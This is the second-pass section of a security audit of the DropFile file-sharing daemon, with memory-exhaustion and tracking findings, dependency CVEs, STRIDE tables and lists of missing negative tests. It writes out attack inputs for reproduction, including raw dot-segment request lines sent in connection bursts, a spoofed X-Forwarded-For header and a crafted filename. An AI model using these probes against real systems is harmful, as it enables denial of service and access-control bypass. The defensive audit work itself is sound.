- **Problem:** the client requests chunks of 512 KiB (`application.properties:21`) but accepts responses of up to 5 MiB, and it holds about three copies of each response while decrypting it.
- **Scenario:**
  - A trusted peer from which the user downloads pads every chunk response to just under 5 MiB.
  - Each response then costs about 15 MiB of heap, so ten parallel chunk requests hold about 150 MiB. Honest responses take about 15 MiB in total.
  - The padded chunks fail the size check and are retried, so the pressure lasts.
  - Together with other work in the 256 MB heap, this can end in an `OutOfMemoryError` on the downloading node.
- **Access needed:** a trusted peer (paired) from which the user downloads.
- **Attacker gains:** memory pressure on the downloading daemon, possibly an `OutOfMemoryError`. The downloaded data stays protected by the size check and the final SHA-256.
- **CWE:** CWE-770.
- **Status:** measured at unit level: decrypting one 5 MiB response through the bundled code path allocates 15.0 MiB. The parallel case was computed, not run.
- **Fix direction:**
  - Cap each response at the requested chunk size plus the protocol overhead, instead of the global 5 MiB.
  - Optionally, decrypt with `doFinal(ByteBuffer, ByteBuffer)` into one buffer to save a copy.
  - Keep the tag check over the whole message. Streaming decryption without releasing unauthenticated plaintext would need chunked AEAD.

### Area 12: LAN discovery (second pass)

#### 12.1 [low] Announcements broadcast a persistent node fingerprint on every Wi-Fi network

- **Where:**
  - `application.properties:50-52`: multicast is on by default (group 239.10.10.10, port 19180).
  - `DiscoveryMulticastProducer.java:39` sends an announcement every 5 s.
  - `DiscoveryMulticastProducer.java:96-125` builds it: the IPv4 addresses of the Wi-Fi interfaces with the daemon port, signed, with the fingerprint next to them. Nothing is encrypted.
  - `InetLocalAddressService.java:17-68` chooses the Wi-Fi interfaces by name. When there is no Wi-Fi address, nothing is sent.
- **Problem:** the fingerprint comes from the persistent node identity (`conf/.node.identity.bin`), so it never changes. As long as the daemon runs, it tells every listener on each Wi-Fi network it joins who it is, where it is, and that a DropFile port is open.
- **Scenario:** a laptop runs the daemon in a café, at a conference and at work. Anyone on those networks can record the announcements without any key. They can link the device across places and days by its fingerprint, and they learn which address and port to probe, for example for 8.1.
- **Not the accepted item:** `CLAUDE.md` accepts addresses in announcements as hints that a trusted peer can use against the daemon. This finding is about what an untrusted listener learns.
- **Access needed:** a machine on the same Wi-Fi segment (the multicast TTL keeps announcements on the LAN). No key.
- **Attacker gains:** tracking of the device across networks and time, and the location of an open peer plane. No access to data.
- **CWE:** CWE-359 (exposure of private personal information), CWE-200.
- **Status:** confirmed by code; no packets were captured.
- **Fix direction:**
  - Make discovery opt-in, or limit it to networks that the user marks as trusted.
  - Alternatively, replace the fingerprint with an identifier that only trusted peers can recognize, for example an HMAC over the current time window with a key from each trust relation. There is no compatibility to keep.

### Area 13: launchers and Docker (second pass)

#### 13.1 [low] The launchers keep a JVM running after an `OutOfMemoryError`

- **Where:** `release/unix/dropfd:23-26`, `release/portable/bin/dropfd:22-25`, `release/windows/dropfd.cmd:32-35` and `release/portable/bin/dropfd.cmd:31-34` pass `-XX:ActiveProcessorCount`, `-Xmx` and `-Xms`. None of them passes `-XX:+ExitOnOutOfMemoryError` or a heap-dump option.
- **Problem:** after an `OutOfMemoryError` (8.1, 9.1, 11.1 or 6.2), the JVM keeps running. If the error hits a platform thread, that thread is gone. Such threads are the Tomcat acceptor and poller, a scheduler, and the multicast listener. The daemon can then stop accepting connections, or stop its idle shutdown, while the process lives on and keeps the port.
- **Scenario:** 8.1 is repeated until an allocation in the Tomcat poller fails. From then on, the daemon accepts no connection, but the port stays taken, so a new daemon cannot start until the user kills the process.
- **Access needed:** whatever triggers the `OutOfMemoryError`. For 8.1, that is network access only.
- **Attacker gains:** a temporary denial of service becomes one that lasts until someone restarts the daemon.
- **CWE:** CWE-703 (improper check or handling of exceptional conditions).
- **Status:** partly reproduced. In the 8.1 runs the daemon recovered every time. With five concurrent folder downloads (9.1) the Tomcat poller thread died of an `OutOfMemoryError` and the daemon stopped answering while the process kept running, in two of three independent runs (commit `f03758d6`).
- **Fix direction:**
  - Fix 8.1 first.
  - Then add `-XX:+ExitOnOutOfMemoryError` to the daemon launchers, so that a broken JVM exits. The user can start it again with `dropf start`. In Docker, a restart policy (13.2) brings it back on its own.

#### 13.2 [low] The Docker image runs the daemon as root, without heap or CPU limits

- **Where:**
  - `docker/Dockerfile:27` and `:36`: the runtime stage has no `USER`, and `ENTRYPOINT ["java", "-jar", "daemon.jar"]` passes neither `-Xmx` nor `-XX:ActiveProcessorCount`.
  - The compose files publish the port (`docker/docker-compose.yaml:11`, `docker/docker-compose.no-mount.yaml:11`).
- **Problem:**
  - The container runs as root, so any future code-execution bug in the daemon or in a library would run as root inside the container.
  - Without `-Xmx`, the JVM takes a quarter of the container limit, or of the host memory when there is no limit. Without a processor count, it sizes its pools for the host CPUs.
  - The tested profile of 1 CPU and 256 MB therefore does not apply to the image.
- **Access needed:** none on its own; it raises the impact of other findings.
- **Attacker gains:** nothing directly. Under 8.1, the daemon in the image fills a quarter of the host memory before it fails.
- **CWE:** CWE-250 (execution with unnecessary privileges), CWE-770.
- **Status:** confirmed by code.
- **Fix direction:**
  - Add a non-root `USER` that owns the data volume.
  - Pass the same `-Xmx` and `-XX:ActiveProcessorCount` defaults as the launchers, for example through `JAVA_TOOL_OPTIONS` in the compose files.
  - Add a `restart:` policy once 13.1 is done.

### Area 14: dependencies (second pass)

Versions bundled in the daemon jar (`BOOT-INF/lib`):

- Spring Boot 4.1.0 (`dropfile-daemon/pom.xml:8`), Spring Framework 7.0.8, Spring Security 7.1.0 and Tomcat 11.0.22;
- jackson-core 2.21.4 and 3.1.4, and Logback 1.5.34;
- zip4j 2.11.5 (`dropfile-daemon/pom.xml:18`);
- commons-lang3 3.20.0, commons-io 2.22.0, picocli 4.7.7 and ZXing 3.5.3.

Advisories were looked up on 2026-12-21; the sources are listed under "Sources" below. The CVE identifiers below were not re-verified against a live CVE database independently of that lookup; check them before acting on an upgrade for this reason alone.

#### 14.1 [medium] Tomcat 11.0.22 lacks fixes in the async-dispatch path that every peer request takes

- **Where:** Tomcat 11.0.22, the version that Spring Boot 4.1.0 manages. Every handshake, tunnel and quickshare request runs as a `WebAsyncTask` (for example `ServerQuickShareRestController.java:98`), which ends with `AsyncContext.dispatch()`.
- **Problem:** Tomcat 11.0.23–11.0.30 fixed 66 issues.
  - Two concern code that this deployment uses:
    - CVE-2026-137115 (Important): a connection leak in `AsyncContext.dispatch()`;
    - CVE-2026-137599 (Moderate): cubic CPU time in context-path normalization after `AsyncContext.dispatch()`.
  - Two more apply only behind a reverse proxy, such as a Cloudflare Tunnel:
    - CVE-2026-136767: request smuggling with bare LF line endings;
    - CVE-2026-77756: `Transfer-Encoding` on HTTP/1.0 requests.
  - The rest need features the daemon does not use: HTTP/2, AJP, WebSocket, WebDAV, clustering, realms, the rewrite valve, TLS or security constraints.
- **Scenario:** if an unauthenticated peer-plane request can trigger the leak, repeating it exhausts `server.tomcat.max-connections=80` (`application.properties:63`). After that, nothing can connect, the local CLI included, until a restart. The advisories do not say enough to tell whether a request that DropFile rejects with a 404 reaches the leaking path.
- **Access needed:** network access to the port, if the issue can be triggered as described.
- **Attacker gains:** connections exhausted, or CPU time on the single core.
- **CWE:**
  - CWE-772 (missing release of a resource), for the leak;
  - CWE-407 (inefficient algorithmic complexity), for the normalization;
  - CWE-444 (HTTP request smuggling), for the proxy cases.
- **Status:** confirmed by version; the dot-segment trigger named in the upstream fix commit for CVE-2026-137115 was attempted and not reproduced (`finding-breaker` and `finding-confirmer`, independently, 2026-12-22, base `73df4c0d`).
  - The upstream fix commit for CVE-2026-137115 ("Fix `AsyncContext.dispatch()` when the request URI contains dot segments") describes the trigger as a request URI that, once dot segments are resolved, climbs outside the deployed application's context path. DropFile has no configured context path (`server.servlet.context-path` is absent from `application.properties`), so it is deployed at Tomcat's root context, which the advisory text alone does not rule in or out as reachable here.
  - Tried against a local build of this base commit, with the launcher's JVM limits (`-XX:ActiveProcessorCount=1 -Xmx256m -Xms256m`): a raw TCP socket (not a URL-normalizing HTTP client) sent `GET /s/qs/../s/qs/doesnotexist`, `GET /s/h/../s/h` and `GET /s/t/../s/t` with the literal dot segments on the request line, in bursts of 100 connections each, none closed by the client.
  - Tomcat's connector rejects the literal dot-segment request line with `400 Bad Request` and `Connection: close` before the request reaches any controller or `AsyncContext.dispatch()`; `netstat` showed only `TIME_WAIT`, no accumulation. A brand-new connection after each burst got a normal `404` at ordinary latency (17–37 ms) in all 3 independent confirmation runs, matching the pre-burst baseline; the daemon process stayed alive throughout.
  - This rules out only the three dot-segment shapes tried. It says nothing about a request that passes Tomcat's own URI validation but still reaches a corrupted async context-path recomputation by some other byte pattern, nor about CVE-2026-137599 (the CPU-cost defect, not attempted), nor about the two reverse-proxy-only entries.
  - The first attempt above used a nonexistent quickshare id; `ServerQuickShareRestController.download()` throws synchronously (`KeyValueStore.getRequired()`) before any `WebAsyncTask` is built for an unknown id, so that attempt never reached the dispatch path for `/s/qs`. The maintainer re-ran the same three dot-segment shapes by hand (2026-12-22, same base) against a real, non-expired, multi-use quickshare link, and separately confirmed that `/s/h` and `/s/t` build their `WebAsyncTask` unconditionally, before any validation, so they need no such precondition. All three shapes, against the real link and against `/s/h`/`/s/t`, still got `400 Bad Request` from Tomcat's connector in all 600 burst connections (200 per shape); the connection table returned to just the listening socket after the burst closed, and three fresh requests afterward answered at 8-29 ms, matching the baseline. The result is unchanged, now without the nonexistent-id gap in the first attempt.
- **Fix direction:** upgrade Tomcat to 11.0.30 anyway. Spring Boot 4.1.3 (see 14.2) still manages 11.0.27, so set the `tomcat.version` property as well. The dependency is confirmed outdated and the advisories cover more than the one trigger shape that was ruled out here; there is no cost to taking the fix.

#### 14.2 [low] Other dependencies are behind their fixed releases; none of those advisories applies

| Library (bundled) | Advisories | Applies to DropFile? | Fixed in |
|---|---|---|---|
| Spring Boot 4.1.0 | CVE-2026-59414 (critical; trailing-slash matching in `EndpointRequest` and `PathRequest`), CVE-2026-59411 (Cloud Foundry actuator) | No: the daemon uses neither the Actuator request matchers nor Cloud Foundry. | 4.1.3 |
| Spring Framework 7.0.8 | 17 advisories: CVE-2026-47883 to -47893, CVE-2026-59280 to -59283, CVE-2026-59313, CVE-2026-59314 | No. They concern XsltView, SSE, WebFlux, SpEL, `EscapedErrors`, response splitting through `ContentDisposition` and list growth in data binding; none touches form or multipart parsing. Quickshare does build `Content-Disposition` with `ContentDisposition`, but Tomcat replaces control characters in header values, so the header cannot be split. | 7.0.9 |
| Spring Security 7.1.0 | CVE-2026-41707 (DPoP), CVE-2026-47877 (XSS in the authorization-server consent page), CVE-2026-59276 (Digest and remember-me timing), CVE-2026-47841 (WebAuthn with distributed sessions), CVE-2026-59270 (LDAP), CVE-2026-59273 (SpEL injection in 7.1.0–7.1.2; reported by a single source) | No. The daemon uses only its own filters in a `SecurityFilterChain`, with no authentication mechanism and no SpEL built from requests. | 7.1.3 |
| jackson-core 2.21.4 and 3.1.4 | CVE-2026-142547 (CPU exhaustion through hash collisions of long property names) | Limited. Unauthenticated JSON is capped at 128 KiB and parsed into records with `FAIL_ON_UNKNOWN_PROPERTIES`, so the first unknown name ends the parse. Inside the tunnel, only trusted peers send JSON. | 2.21.10 and 3.1.10 |
| Logback 1.5.34 | CVE-2026-13006 (code execution through a crafted configuration file) | No: it needs write access to the configuration of the user's own installation. | 1.5.37 |
| zip4j 2.11.5 | CVE-2026-149241 (symlinks during extraction); an oss-security post of 2026-12-07 reports seven further issues without CVE ids | No for CVE-2026-149241: DropFile never extracts archives. The seven issues were not identified (see "Not covered"). | none yet |
| commons-io 2.22.0, picocli 4.7.7, ZXing 3.5.3 | none found | | |

The bundled versions already include the fixes for CVE-2026-68494 (jackson-core), CVE-2026-10532 (Logback), CVE-2023-22899 (zip4j) and CVE-2025-48924 (commons-lang3).

- **Status:** confirmed by version, with applicability checked against the code.
- **Fix direction:**
  - Upgrade to Spring Boot 4.1.3.
  - Check that it manages Spring Framework 7.0.9, Spring Security 7.1.3, jackson-core 2.21.10 and 3.1.10, and Logback 1.5.37, and override the versions that it does not.
  - This is normal maintenance; none of it is urgent for DropFile.

## STRIDE per message type (second pass)

Two attacker models:

- **Outsider:** anyone who can reach the port, the LAN or a quickshare link without a trust relation. This includes an attacker on the network path who does not hold the access key; an attacker who does hold it is accepted by design.
- **Malicious peer:** a peer that the user paired with, so it holds a trust relation and session keys, and that acts against the user.

Repudiation does not apply to any message: DropFile keeps no audit log and makes no non-repudiation claim. The R rows below say so only once.

### `POST /s/h`: handshake request

The request carries `accessKeyId`, an encrypted `payload` (`requestId`, `clientSalt`, `publicKeyRSA`, `publicKeyDH`), a `nonce` and a `signature`.

| | Outsider | Malicious peer |
|---|---|---|
| Spoofing | Needs the access key. The payload is AEAD-encrypted under a key derived from it, with the key id as AAD, and the RSA signature proves possession of the new key pair. An unknown or used key gets a 404. | Same as an outsider: a new pairing needs a new access key. |
| Tampering | AEAD and the signature fail on any change. | Same. |
| Repudiation | Not applicable (see above). | Not applicable. |
| Information disclosure | The key id is the SHA-256 of a 60-bit key, so a recorded request allows an offline search of 2^60 hashes. A recovered key is useless once consumed or expired, and the payload carries only salts and public keys. | Same. |
| Denial of service | The key is consumed before decryption (known), so an on-path attacker can burn it by blocking the request. The fuse (accepted). 8.1 works on this path too. | Same. |
| Elevation of privilege | None found. | None found. |

### `/s/h`: handshake response

The response carries an encrypted `payload` (`requestId`, node keys signed by the node identity, `serverSalt`, `publicKeyRSA`, `publicKeyDH`), a `nonce` and a `signature`.

| | Outsider | Malicious peer |
|---|---|---|
| Spoofing | Only a holder of the access key can produce a response that decrypts under the server-direction key. The node keys are signed by the node identity and bound to the handshake (1.1). A relayed response is accepted by design. Whoever answers at the connect address can spoof CLI output through parser errors (10.1). | Same. |
| Tampering | AEAD and signatures. | Same. |
| Information disclosure | Public keys and salts only. The tunnel keys come from X25519 and never travel. | Same. |
| Denial of service | `HandshakeClient` reads at most 8 KiB within 30 s, requires status 200 and does not follow redirects. | Same. |
| Elevation of privilege | None found. | None found. |

### `POST /s/h/s`: session renewal

The request carries `fingerprint`, a `payload` (`requestId`, `clientSalt`, `publicKeyDH`, `timestamp`) and a `signature`. The response carries `fingerprint`, a signed `payload` (`requestId`, `serverSalt`, `publicKeyDH`) and its `signature`.

| | Outsider | Malicious peer |
|---|---|---|
| Spoofing | Must be signed by the RSA key stored for the fingerprint; otherwise the answer is a 404. | Can renew only its own session. Sessions are keyed by fingerprint, so a session id chosen by the client cannot reach another peer's session. |
| Tampering | Signatures in both directions, with domain-separation labels. | Same. |
| Information disclosure | The fingerprint, salts and X25519 public keys travel in clear; they are public values. A fresh X25519 key per session gives forward secrecy between sessions. | Same. |
| Denial of service | The payload is parsed before the signature check, but within the 128 KiB cap (known). The fuse. | Frequent renewals cost an RSA signature and an X25519 agreement each and hold handshake permits: fuse class (accepted). |
| Elevation of privilege | None found. | None found. |

### `POST /s/h/r`: readiness

The request carries `fingerprint`, a signed `payload` (`requestId`, `timestamp`) and its `signature`. The response carries a signed `requestId`.

| | Outsider | Malicious peer |
|---|---|---|
| Spoofing | Trusted keys sign both directions, and the response is bound to the request id. | Can make the daemon send readiness requests to LAN addresses (accepted). |
| Tampering | Signatures. | Same. |
| Information disclosure | No secrets. | Same. |
| Denial of service | The fuse. | The fuse. |
| Elevation of privilege | None found. | None found. |

### `POST /s/t`: tunnel request

The request carries `fingerprint`, a `nonce` and an AEAD `payload` (`requestId`, `command`, `configuration`, `timestamp`).

| | Outsider | Malicious peer |
|---|---|---|
| Spoofing | Needs the session key of that fingerprint, with the fingerprint and direction in the AAD. Otherwise the answer is a 404, after an AEAD check that costs little. | Can speak only as itself. |
| Tampering | AEAD. | Same. |
| Information disclosure | The command and its arguments are encrypted. The fingerprint, sizes and timing are visible, so file sizes can be estimated from the traffic. | Sees only what is shared with it. |
| Denial of service | The fuse. 8.1 works on this path too. | The replay map grows (6.2, accepted). Chunk and compression work stays within the server chunk limits (128 KiB to 4 MiB) and the 20 tunnel permits. |
| Elevation of privilege | Unknown command names are rejected (`CommandHandlerExecutor.java:59`). | Handlers check the share id, the position and the size, and the chunk handler validates the shared file again (3.2, fixed). No path to files outside the shares was found. |

### `/s/t`: tunnel response

The response is the request id as a prefix, followed by a gzip stream wrapped in AEAD.

| | Outsider | Malicious peer |
|---|---|---|
| Spoofing | AEAD with the other direction's key, and the request id is compared in constant time (`HttpTunnelClient.java:254`). | Can spoof CLI output and log lines through parser errors (10.1). |
| Tampering | AEAD. | Downloaded data is checked by the size of each chunk and the final SHA-256. |
| Information disclosure | Sizes are visible. | Not applicable. |
| Denial of service | An on-path attacker can drop or delay responses, as on any network. | Three copies of each response in memory (11.1). The gzip output is capped at 5 MiB, so a decompression bomb does not work. |
| Elevation of privilege | None found. | None found. File names go through `sanitizeFilename`, and the destination path is checked. |

### Multicast announcement (UDP 239.10.10.10:19180)

The datagram carries `fingerprint`, a signed `payload` (`requestId`, `addresses`, `timestamp`) and its `signature`.

| | Outsider | Malicious peer |
|---|---|---|
| Spoofing | Must be signed by the node identity of a trusted peer. Unknown fingerprints are ignored, and `DiscoveryPeerStoreGarbageCollector` removes them. | Can announce any addresses for itself (accepted: addresses are hints). |
| Tampering | Signature. | Same. |
| Information disclosure | The fingerprint, the Wi-Fi addresses and the port travel in clear (12.1). | Same. |
| Denial of service | A datagram flood starves the carrier (6.1, accepted). The receive buffer is 1024 bytes, and replays are rejected. | Same. |
| Elevation of privilege | None found. | None found. |

### `GET /s/qs/{id}`: quickshare download

| | Outsider (a trusted peer has no extra power here) |
|---|---|
| Spoofing | The 60-bit link id is a bearer credential. Secure mode adds a 96-bit generated password, sent separately. |
| Tampering | Insecure mode is plain HTTP, and anyone on the path can change it; the README documents this. In secure mode, AES-256 with HMAC-SHA1-80 per entry (WinZip AE-2) detects changes to the content. The zip structure itself is not authenticated, so tampering breaks extraction instead of changing data. |
| Information disclosure | Secure mode hides file names (the outer entry is named `inner.zip`) but not the archive size. The archive key comes from PBKDF2-HMAC-SHA1 with 1000 iterations and a 2-byte verifier, as the format fixes. A generated password is out of reach of an offline search; a short custom one is not, as the README warns. |
| Denial of service | Folder archives (9.1). Single-use links burned by previews (accepted). The fuse. |
| Elevation of privilege | Paths are validated again at download (3.4, fixed), and there is no write path. |

## Cryptography checks (second pass)

- **AEAD nonces (NIST SP 800-38D, section 8.3):**
  - ChaCha20-Poly1305 keys are per session and per direction, and nonces are 96 random bits.
  - The server accepts a session for 75 minutes (`DefaultTunnelDispatcher.java:42`); the client renews after 60 (`TunnelClientRefreshableSessionDecorator.java:29`).
  - Even if 20 parallel requests completed every 15 ms, one key would encrypt about 6 million messages. That is far below the limit of 2^32 messages with random nonces, and the chance of a nonce collision stays about 2^-52.
- **Key sizes (NIST SP 800-57 Part 1 Rev. 5):** RSA-2048 gives 112-bit security, which is acceptable through 2030. X25519 gives about 128 bits. HKDF-SHA256 uses labels from `CryptoDomainSeparationConstants` (SP 800-56C).
- **Constant-time comparisons:**
  - The request-id marker is compared in constant time.
  - Signatures are verified through JCA.
  - Access keys and quickshare ids are looked up as map keys; the access key by its SHA-256, so the lookup time reveals nothing usable.
  - The token comparison is known and accepted in this file (see 6.2's area and "Checked without findings" below).
- **Store file encryption:** one key and one constant AAD serve all encrypted files, with random nonces. This is obfuscation by design; no finding.
- **zip4j AES, left unverified by the first pass:** the bytecode of the bundled 2.11.5 shows the following.
  - AES-256 in the WinZip AE-2 format, which stores no CRC of the plaintext.
  - A 16-byte salt from `SecureRandom`.
  - PBKDF2-HMAC-SHA1 with 1000 iterations, and a 2-byte password verifier.
  - HMAC-SHA1 truncated to 80 bits per entry.
  - The password is encoded as UTF-8.

  The generated 16-character password (96 bits) is out of reach of an offline search. A custom `--secret` with little entropy is not, which `README.md` already says. The format fixes the iteration count and the verifier, so DropFile cannot raise them.

## Zip slip and zip bomb: ruling (second pass)

- **Zip slip on the DropFile side: not possible.**
  - Neither the daemon nor the CLI extracts archives. zip4j is used only to write them (`StreamingArchiveService`), so CVE-2026-149241 (zip4j extraction and symlinks) does not apply.
  - Peer downloads are written under a name passed through `sanitizeFilename`, with `resolve`, `normalize` and `startsWith` checks.
- **Zip slip for the recipient: possible with daemons on Linux and macOS**, through entry names that DropFile writes (9.2).
- **Zip bomb: not applicable.**
  - DropFile decompresses only gzip tunnel responses from trusted peers, and it caps the decompressed stream at 5 MiB (`HttpTunnelClient.java:166-187`).
  - It never inflates zip data, and requests are not compressed.
- **The cost of producing archives** is covered by 9.1.

## Logging review (second pass)

All log calls were searched for the daemon token, access keys, quickshare passwords and decrypted payloads.

- The token is never logged. `TokenService` checks its length and UUID format without logging it.
- Access keys appear only by their id, the SHA-256 (for example `HandshakeFacade.java:69`).
- Quickshare archive passwords are not logged.
- Decrypted tunnel payloads are not logged as such. Parser messages about them are (10.1), and those can carry pieces of the peer's own JSON. They go to the log file in the DropFile folder, which the user is expected to close (`README.md`, "Machines shared with other users").
- Foreign strings reach log messages without escaping: see 10.1.

## Thread safety, shutdown and restart (second pass)

- **Singleton beans:** mutable fields are `volatile`, are guarded by `synchronized` (`MulticastProducer`, `MulticastListener`), or are concurrent collections and atomics (`TunnelClientRefreshableSessionDecorator`, `ReplyAttackGuard`, `GarbageCollectorFacade`). No race was found.
- **Stores:**
  - Every mutation runs under the write lock. The cache is reset after a mutation and filled again under the read lock. No lost update was found.
  - A crash between writing the temporary file and the move leaves an orphan `Unconfirmed-*.dropfile` in `conf/` and the old file intact.
- **Downloads:** in `ConcurrentTaskService` and `RetryExecutor`, cancellation waits for the tasks, so no thread outlives its download.
- **Shutdown:**
  - `spring.lifecycle.timeout-per-shutdown-phase=-1` (`application.properties:2`) makes `DefaultLifecycleProcessor` wait -1 ms, that is, not at all, so shutdown cuts transfers at once.
  - Temporary download files are removed at the next start (`CleanupFileDownloadApplicationInitializationPhase`).
  - No resource outlives the process.
- **Restart:** each start creates a new token. In-memory access keys, links and sessions are lost by design. The replay warm-up blocks old `/s/h/s` requests (known).
- **Idle shutdown:**
  - An unauthenticated request in flight delays only the soft timeout (30 min); the hard timeout (twice that) still fires.
  - Answers with a 404 do not count as activity, so an outsider cannot keep the daemon alive.

## Minor notes

Not findings on their own, but worth fixing together with the related ones:

- `SafePathResolverHelper.sanitizeFilename` does not reject Windows reserved names (`NUL`, `CON` and others), so such a download fails at the final move.
- `sanitizeFilename` strips leading dots before it removes `\p{C}` characters, so a name such as `"\u0000.bashrc"` still becomes a hidden file. It stays inside the destination directory; traversal is still blocked.
- `StreamingArchiveService.java:73`, `:97` and `:115` deliberately leave the archive streams open on error, so that no central directory is written for a broken stream. The `Deflater` inside keeps its native memory until the garbage collector runs its cleaner, so aborted downloads hold native memory a little longer. CWE-401; no practical effect was found. (second pass)
- `ApiQuickShareFacade.java:152`: `quickshare ls` walks each shared folder on every call to compute its size. That took 2 s for 100,000 files on the test machine, on a virtual thread that shares the carrier (see 9.1). (second pass)
- Orphan `Unconfirmed-*.dropfile` files left by a crash during a store write are not removed at startup (CWE-459). Their names are random, so they do not block writes. (second pass)
- RSA-2048 identity keys fall below the recommended strength after 2030 (SP 800-57). The node identity is persistent, so plan a move to RSA-3072 or Ed25519 before then. (second pass)

## Missing negative tests

Current state:

- `ReplyAttackGuardTest` has 47 unit tests (warm-up, drift boundaries, replays, purge); that is enough at the unit level.
- Handshake: `ServerHandshakeFailureIntegrationTest` has 4 negative tests, all for `/s/h`. `/s/h/s`, `/s/h/r` and the client side are covered only by success cases.
- `DefaultTunnelDispatcher`, `/s/t` and `HttpTunnelClient` have no negative tests at all.

### Handshake

- [ ] Reuse of an already consumed access key with a new request id.
- [ ] Tampered ciphertext, nonce or tag; AAD built from another key id. Also pin down that the key is consumed in this case (see the comment at `ServerHandshakeFailureIntegrationTest.java:141`).
- [ ] Key substitution: key A in the payload, signature made with key B.
- [ ] Invalid X25519 key: all zeros, a small-order point, wrong length.
- [ ] Domain separation: a signature that is valid over the content but made with another operation's label.
- [ ] `/s/h/s` and `/s/h/r`: unknown fingerprint, signature by another trusted peer's key, replay, expired timestamp, request during the warm-up after a restart.
- [ ] After `revoke`, requests to `/s/h/s`, `/s/h/r` and `/s/t` get 404.
- [ ] The client rejects a server response with a bad signature, a wrong label, a foreign request id. (Node keys bound to another exchange or signed by another key: done, `HandshakeNodeKeysBindingTest`.)
- [ ] A body over 128 KB gets 404 and changes no state.
- [ ] In every case above the response is the same 404 with the same body, so it does not reveal the reason.

### DefaultTunnelDispatcher

- [ ] Unknown fingerprint.
- [ ] Session older than `SESSION_TTL` (1 h 15 min, `DefaultTunnelDispatcher.java:42`).
- [ ] Old keys after a session renewal (`sessionId` mismatch).
- [ ] A flipped bit in the ciphertext. Check in particular that the request id is not registered: a later honest request with the same id must pass.
- [ ] AAD with another fingerprint.
- [ ] Reflection: a request encrypted with the key of the reverse direction (server to client).
- [ ] Exact replay of a captured request.
- [ ] Timestamp outside the allowed window.
- [ ] Unknown command, or malformed JSON inside a valid envelope.
- [ ] Client side: a tampered response, a foreign request-id marker, a truncated response.
- [x] Chunk handler bounds: `take` above the maximum or below the minimum, `position` past the end of the file or negative.

### ReplyAttackGuard (integration level)

- [ ] On all five paths (`/s/h`, `/s/h/s`, `/s/h/r`, `/s/t`, multicast), a forged request with request id X does not block a later honest request with the same X.
- [ ] `DiscoveryMulticastListener`: a replayed datagram, an untrusted fingerprint and a bad signature leave the peer store unchanged.
- [ ] Behavior when the system clock is set back.

### Regression tests for other findings

- [ ] `X-Forwarded-For: 127.0.0.1` from a non-loopback address gets 404 (2.2).

## Tests that would pin the second-pass fixes

- [x] A form-encoded PUT, PATCH or DELETE body larger than the cap is cut off, with no `OutOfMemoryError` (8.1) — pinned at the root cause instead: `FormContentAndMultipartDisabledIntegrationTest` asserts neither filter is registered, so the vulnerable code path cannot run at all. A live oversized-PUT reproduction was not added as an automated test (it needs an actual multi-megabyte streamed body, which is slow and heap-sensitive to run in CI); `finding-breaker`/`break-finding` can still be used by hand to re-confirm the live behavior.
- [x] A multipart body larger than the cap is refused (8.1) — same caveat: `FormContentAndMultipartDisabledIntegrationTest` pins down that no `MultipartResolver` is registered, rather than driving a live oversized multipart POST.
- [ ] With one carrier, a folder archive of many files does not delay a concurrent request beyond a set bound (9.1).
- [x] On Linux, a file name with backslashes produces no entry name with `..` (9.2) — `StreamingArchiveServiceZipEntryNameTest` (skipped on Windows, where a backslash is a path separator, not an attackable filename character).
- [ ] An error body with ESC, BEL, CR and LF is printed escaped by the CLI and logged escaped by the daemon (10.1).
- [ ] A chunk response larger than the requested chunk plus the overhead is refused before decryption (11.1).

## Checked without findings

Recorded so that these parts are not re-audited from scratch.

- **Crypto and protocol:**
  - Signature labels are unique, and none is a prefix of another. Signed data starts with `{`, so concatenation without a separator cannot collide. Each key signs only its own message types.
  - Nonces are 96-bit and random per message, keys are separate per direction, and the AAD uses fingerprints, so reflection fails.
  - AEAD and signature checks run before replay registration, so the replay cache cannot be poisoned without authentication. Replay retention (`ttl + drift + 30s`) covers the validity window, and the warm-up after a restart blocks replays of old `/s/h/s` requests.
  - SunJCE ChaCha20-Poly1305 buffers the whole ciphertext before it checks the tag, and the tunnel client reads the whole response, so no unauthenticated plaintext is released.
  - The JDK X25519 implementation rejects small-order points. Peer-plane errors are a uniform 404.
  - A server response cut short by a file read error is caught by the chunk size check in `FileHelper.write` and by the final SHA-256.
- **HTTP surface:**
  - Filter order is rate limit, then body limit, then loopback and token.
  - The loopback check uses `getRemoteAddr()` before the token, rejects an empty address, and parses `::ffff:127.0.0.1` correctly.
  - No path bypass: Tomcat normalizes `//` and `..`, strips `;params` and rejects `%2F`; Spring matching is case-sensitive, with trailing-slash matching off.
  - No public routes besides Spring's built-in `/error` and `/logout`. Peer-plane errors and invalid tokens get 404.
  - The token comparison (`UUID.equals`) is not constant-time, but it compares two longs on a loopback-only endpoint with 122 random bits, so it cannot be exploited over the network.
  - The CLI `HttpClient` does not follow redirects. Request bodies are capped at 128 KB.
  - (second pass) Tomcat replaces control characters in response header values with spaces (`Http11OutputBuffer.write(MessageBytes)`). `ContentDisposition` encodes the file name (RFC 5987), so a shared file's name cannot split a quickshare response.
  - (second pass) The order and the path checks of the three DropFile filters were read again. 8.1 is about a filter that runs before them, not about a flaw in them.
- **Stores and files:**
  - `update`, `insert` and `save(key, fn)` run under one write lock, so single-use quickshare is atomic at the store level.
  - The `CacheableFileKeyValueStore` cache stays consistent. Hashing at `share add` runs under the write lock, but `validate` warms the cache, so peer reads are not blocked.
  - Temporary files get random names, so a leftover one does not block writes. `ATOMIC_MOVE` replaces a symlink itself, not its target.
  - A corrupted encrypted file fails closed with `AEADBadTagException`. Corrupted JSON fails at startup without silent data loss (except the zero-length case in 3.3).
  - `sanitizeFilename` blocks traversal. `validateSensitiveDaemonPath` and `safeExistingRealPathRegularFileResolver` compare real paths both ways, so the parent of `conf/` is refused as well.
- **Downloads and quickshare:**
  - The final SHA-256 check runs before the move (`SingleRunDownloadProcedure.java:237-248`).
  - The destination path uses `resolve`, `normalize` and `startsWith`; duplicates are checked under `synchronized`; an existing file is refused; the move is atomic.
  - Temporary files are deleted in `finally` and at startup (`CleanupFileDownloadApplicationInitializationPhase`).
  - Decrypted and decompressed tunnel responses are capped at 5 MB (`HttpTunnelClient`).
  - Tunnel streams are closed by try-with-resources plus `onTimeout` and `onError` (`ServerTunnelRestController`).
  - Link ids have 60 bits and archive passwords 96 bits, both from `SecureRandom`.
  - Directory walks do not follow symlinks (`NOFOLLOW_LINKS`, `toRealPath().startsWith(realSourceDir)`), and daemon paths are excluded. There is no zip slip on the daemon side, since it never extracts archives.
  - The daemon logs no secrets (token, access key, archive password).
- **CLI:**
  - The token is read from the encrypted file for every command and sent only to the configured host. Error output and `--stacktrace` do not contain it.
  - The CLI never writes to the stores and never creates the seed.
